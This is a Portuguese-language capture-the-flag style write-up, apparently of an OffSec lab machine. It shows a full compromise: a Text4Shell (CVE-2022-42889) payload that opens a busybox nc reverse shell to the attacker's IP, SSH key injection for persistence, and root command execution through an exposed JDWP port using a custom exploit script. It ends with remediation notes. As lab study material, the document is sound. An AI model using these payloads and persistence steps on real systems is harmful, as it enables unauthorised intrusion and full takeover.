---
tags: [pentest, ctf, writeup, offsec, text4shell, jdwp, linux, java]
alvo: "192.168.131.150"
hostname: "oscp"
plataforma: "OffSec"
servico: "Apache Tomcat / Spring Boot"
cve: "CVE-2022-42889"
nivel: "Hard"
status: "rooted"
data: "2026-09-30"
atacante_ip: "192.168.45.167"
---

# Walkthrough — Berlin (192.168.131.150)

> **📁 Artefatos:** ver pasta [`www/`](www/) — `jdwp3.py` (exploit JDWP customizado para Python 3)

---

## Índice

- [Visão geral da cadeia](#visão-geral-da-cadeia)
- [Como pensar neste alvo](#como-pensar-neste-alvo)
- [Conceitos para iniciante total](#conceitos-para-iniciante-total)
- [Pré-requisitos](#pré-requisitos)
- [Fase 1 — Reconhecimento](#fase-1--reconhecimento)
- [Fase 2 — Enumeração Web](#fase-2--enumeração-web)
- [Fase 3 — Exploração Text4Shell](#fase-3--exploração-text4shell)
- [Fase 4 — Pós-exploração e acesso persistente](#fase-4--pós-exploração-e-acesso-persistente)
- [Fase 5 — Escalação via JDWP](#fase-5--escalação-via-jdwp)
- [Troubleshooting real](#troubleshooting-real)
- [Causa-raiz e correção](#causa-raiz-e-correção)
- [Glossário](#glossário)
- [Cadeia de exploração resumida](#cadeia-de-exploração-resumida)

---

## Visão geral da cadeia

```
Recon (nmap) → Tomcat (8080)
  → gobuster → /CHANGELOG → Apache Commons Text 1.8
    → CVE-2022-42889 Text4Shell → /search?query= → RCE como dev
      → SSH key injection → acesso persistente
        → JDWP porta 8000 (root) → tunnel SSH -L
          → jdwp3.py + nc trigger porta 5000
            → exec como root → proof.txt
```

**Resumo executivo:** Berlin expõe Spring Boot com Apache Commons Text 1.8 — vulnerável ao Text4Shell (CVE-2022-42889). RCE inicial como `dev`. Processo JVM root com JDWP na porta 8000 é o vetor de escalação. Via tunnel SSH e exploit JDWP com trigger do evento, executa-se comandos como root.

---

## Como pensar neste alvo

- **Observação inicial:** Tomcat na 8080; `/CHANGELOG` expõe versão de dependência crítica (Commons Text 1.8)
- **Restrição:** `exec()` não retorna output — RCE cego. Reverse shell resolve isso
- **Pergunta ofensiva:** "Como escalo se só tenho shell como dev e não há sudo/SUID óbvio?"
- **Hipótese:** processo JVM com JDWP ativo é exploração clássica em CTFs Java
- **Teste → resultado:** JDWP na 8000 confirmado; exploit requer trigger na porta 5000 para disparar breakpoint

---

## Conceitos para iniciante total

### CVE-2022-42889 (Text4Shell)

- **O que é:** vulnerabilidade na biblioteca Apache Commons Text ≤ 1.9 que executa código durante interpolação de strings com prefixos como `${script:javascript:...}`
- **Por que o bug existe:** `StringSubstitutor.replace()` avalia expressões dinâmicas sem sanitização; o prefixo `script:javascript:` executa via motor Nashorn do JDK
- **Efeito prático:** entrada do usuário que passa pelo `StringSubstitutor` permite RCE
- **Analogia:** campo "Nome" de formulário que executa o que você escrever como fórmula Excel

### JDWP (Java Debug Wire Protocol)

- **O que é:** protocolo de debug remoto da JVM; quando ativado, permite que um debugger execute código arbitrário no processo JVM
- **Por que o bug existe:** em produção, JDWP não deveria estar ativo. Processo iniciado com `-Xdebug -Xrunjdwp:transport=dt_socket,address=8000,server=y`
- **Efeito prático:** qualquer pessoa que alcança a porta 8000 executa código no contexto do processo — aqui, root
- **Analogia:** modo desenvolvedor de um carro de corrida deixado ativo na pista — qualquer um reprograma o motor remotamente

---

## Pré-requisitos

| Item | Valor |
|---|---|
| IP do alvo | `192.168.131.150` |
| IP do atacante (tun0) | `192.168.45.167` |
| Ferramentas | `nmap, gobuster, curl, ssh, nc, jdwp3.py` |
| Wordlist | `/usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt` |
| Exploit JDWP | `www/jdwp3.py` |

---

## Fase 1 — Reconhecimento

### Etapa 1 — Descoberta de portas

```bash
nmap -p- --open -T5 --min-rate=5000 -Pn -n 192.168.131.150
```

**Saída obtida:**

```
PORT     STATE SERVICE
22/tcp   open  ssh (OpenSSH 8.9p1 Ubuntu 3)
8080/tcp open  http (Apache Tomcat)
```

### Etapa 2 — Versões

```bash
nmap -p22,8080 -sC -sV 192.168.131.150
```

```
8080/tcp open  http  Apache Tomcat
|_http-title: Spring Boot App
```

---

## Fase 2 — Enumeração Web

**Enumeração de diretórios:**

```bash
gobuster dir \
  -u http://192.168.131.150:8080 \
  -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt \
  -t 100
```

**Saída obtida:**

```
/search     (Status: 200)
/error      (Status: 500)
/CHANGELOG  (Status: 200)  ← ACHADO CRÍTICO
```

**Ler CHANGELOG:**

```bash
curl -s http://192.168.131.150:8080/CHANGELOG
```

```
Version 0.2
- Added Apache Commons Text 1.8 Dependency for String Interpolation
```

**Apache Commons Text 1.8 → CVE-2022-42889 (Text4Shell). Endpoint `/search?query=` usa StringSubstitutor.**

---

## Fase 3 — Exploração Text4Shell

**Listener no Kali:**

```bash
nc -lvnp 4444
```

**Payload Text4Shell (URL-encoded):**

```bash
curl -s "http://192.168.131.150:8080/search?query=%24%7Bscript%3Ajavascript%3Ajava.lang.Runtime.getRuntime%28%29.exec%28%27busybox%20nc%20192.168.45.167%204444%20-e%20sh%27%29%7D"
```

Payload decodificado:
```
${script:javascript:java.lang.Runtime.getRuntime().exec('busybox nc 192.168.45.167 4444 -e sh')}
```

**Saída no listener:**

```
connect to [192.168.45.167] from (UNKNOWN) [192.168.131.150] 44114
id
uid=1001(dev) gid=1001(dev) groups=1001(dev)
```

---

## Fase 4 — Pós-exploração e acesso persistente

**Estabilizar shell:**

```bash
python3 -c 'import pty;pty.spawn("/bin/bash")'
```

**Flag de usuário:**

```bash
cat /home/dev/local.txt
```

```
ca56ea8e4dc8c1621536fe286840d129
```

**Injetar chave SSH para acesso persistente (mais estável que reverse shell):**

```bash
# No Kali — gerar chave
ssh-keygen -t ed25519 -f /tmp/berlin_key -N ""

# Via shell dev — autorizar chave
mkdir -p /home/dev/.ssh && chmod 700 /home/dev/.ssh
echo "CONTEUDO_DA_berlin_key.pub" >> /home/dev/.ssh/authorized_keys
chmod 600 /home/dev/.ssh/authorized_keys
```

**Conectar via SSH:**

```bash
ssh -o StrictHostKeyChecking=no -i /tmp/berlin_key dev@192.168.131.150
```

---

## Fase 5 — Escalação via JDWP

### Identificar processo vulnerável

```bash
ps aux | grep java
```

```
root  699  java -Xdebug -Xrunjdwp:transport=dt_socket,address=8000,server=y /opt/stats/App.java
dev   680  java -jar /opt/dev/api.jar
```

**Processo root com JDWP na porta 8000 — não exposta externamente.**

### Configurar tunnels SSH

**Tunnel 1 — JDWP (porta 8000 → local 8002):**

```bash
ssh -o StrictHostKeyChecking=no -i /tmp/berlin_key \
  -L 8002:127.0.0.1:8000 -N -f dev@192.168.131.150
```

**Tunnel 2 — StatsApp trigger (porta 5000 → local 5001):**

```bash
ssh -o StrictHostKeyChecking=no -i /tmp/berlin_key \
  -L 5001:127.0.0.1:5000 -N -f dev@192.168.131.150
```

> **Por que dois tunnels?** `App.java` só chama `System.out.println()` — que aciona o breakpoint `PrintStream METHOD_ENTRY` — quando recebe uma conexão na porta 5000. Sem conectar na 5000, o JDWP espera o evento indefinidamente.

### Executar exploit JDWP

**Script wrapper para evitar problemas de timeout:**

```bash
cat > /tmp/run_jdwp.sh << 'EOF'
#!/bin/bash
pkill -f "jdwp3.py" 2>/dev/null; sleep 1
python3 "/root/Documentos/OBSIDIAN/OFFSEC/OSCP - PEN200/CHALLENGE LABS/Bravo/www/jdwp3.py" \
  -t 127.0.0.1 -p 8002 \
  --cmd "cp /root/proof.txt /tmp/berlin_proof.txt" \
  > /tmp/jdwp_out.txt 2>&1 &
JPID=$!
sleep 4
echo "" | nc -w 3 127.0.0.1 5001 2>/dev/null
sleep 5
kill $JPID 2>/dev/null
wait $JPID 2>/dev/null
EOF
bash /tmp/run_jdwp.sh
```

**Saída do exploit (`/tmp/jdwp_out.txt`):**

```
[+] Handshake OK
[+] Sizes obj=8 method=8 thread=8
[+] Event 2 set (SUSPEND_ALL). Resume + connect to port 5000!
[+] Waiting for event...
[+] Event! kind=40 event_thread=0x94b
[+] Event cleared
[+] 5 threads. Looking for usable one...
  thread 0x94b (main): err=0
[+] Runtime instance: 0x950
[!] exec OK!
[+] VM resumed
```

**Ler proof.txt via SSH:**

```bash
ssh -o StrictHostKeyChecking=no -i /tmp/berlin_key dev@192.168.131.150 \
  "cat /tmp/berlin_proof.txt"
```

**Flag de root:**

```
4c46a8258417643a0b9343ca1e50db17
```

---

## Troubleshooting real

| Sintoma | Causa | Solução |
|---|---|---|
| Text4Shell: sem output do exec | `Runtime.exec()` retorna `Process`, não saída | Usar reverse shell (`busybox nc`) ou exfiltrar via curl |
| JDWP esperando evento indefinidamente | App.java só dispara println() ao receber conexão na 5000 | Tunnel SSH para 5001→5000 e `echo "" \| nc -w 3 127.0.0.1 5001` |
| jdwp3.py exit code 144 (hook do sistema) | Processo em background morto por hook | Usar script wrapper bash separado |
| Text4Shell parâmetro errado | Parâmetro `name=` em vez de `query=` | Inspecionar o formulário HTML — campo certo é `query` |
| SSH tunnel EOF | Proxy Python intermediário causava resets | Usar `ssh -L` diretamente sem proxy |

---

## Causa-raiz e correção

| Vulnerabilidade | Causa-raiz | Correção |
|---|---|---|
| CVE-2022-42889 Text4Shell | Apache Commons Text 1.8 com interpoladores de script ativos | Atualizar para ≥ 1.10; desabilitar interpoladores `script`, `dns`, `url` |
| JDWP em produção como root | Processo Java iniciado com flags de debug | Remover `-Xdebug` em produção; se necessário, restringir a `address=127.0.0.1:8000` com autenticação |

---

## Glossário

- **Text4Shell (CVE-2022-42889)** — RCE via interpolação de strings em Apache Commons Text ≤ 1.9; prefixo `${script:javascript:...}` executa código
- **StringSubstitutor** — classe Java do Commons Text que substitui variáveis em strings; vulnerável ao processar entrada do usuário
- **JDWP** — Java Debug Wire Protocol; protocolo de debug remoto da JVM; permite execução de código arbitrário
- **Breakpoint METHOD_ENTRY** — evento JDWP que dispara quando um método específico é chamado; aqui `java.io.PrintStream` print
- **SSH -L (local port forward)** — redireciona porta local para porta remota via túnel SSH
- **busybox nc** — implementação de netcat do busybox; disponível em sistemas Linux quando nc padrão não tem flag `-e`

---

## Cadeia de exploração resumida

```
nmap → Tomcat (8080)
  → gobuster → /CHANGELOG → Commons Text 1.8
    → CVE-2022-42889 → /search?query=${script:javascript:exec(...)}
      → nc -lvnp 4444 → shell como dev
        → cat local.txt → ca56ea8e4dc8c1621536fe286840d129
          → injetar ssh key → ssh -i berlin_key dev@192.168.131.150
            → ps aux → JDWP na 8000 como root
              → ssh -L 8002:127.0.0.1:8000 (JDWP)
              → ssh -L 5001:127.0.0.1:5000 (trigger)
                → jdwp3.py --cmd "cp /root/proof.txt /tmp/..."
                → echo "" | nc 127.0.0.1 5001 (trigger evento)
                  → ssh dev@berlin cat /tmp/berlin_proof.txt
                    → 4c46a8258417643a0b9343ca1e50db17  ✓
```
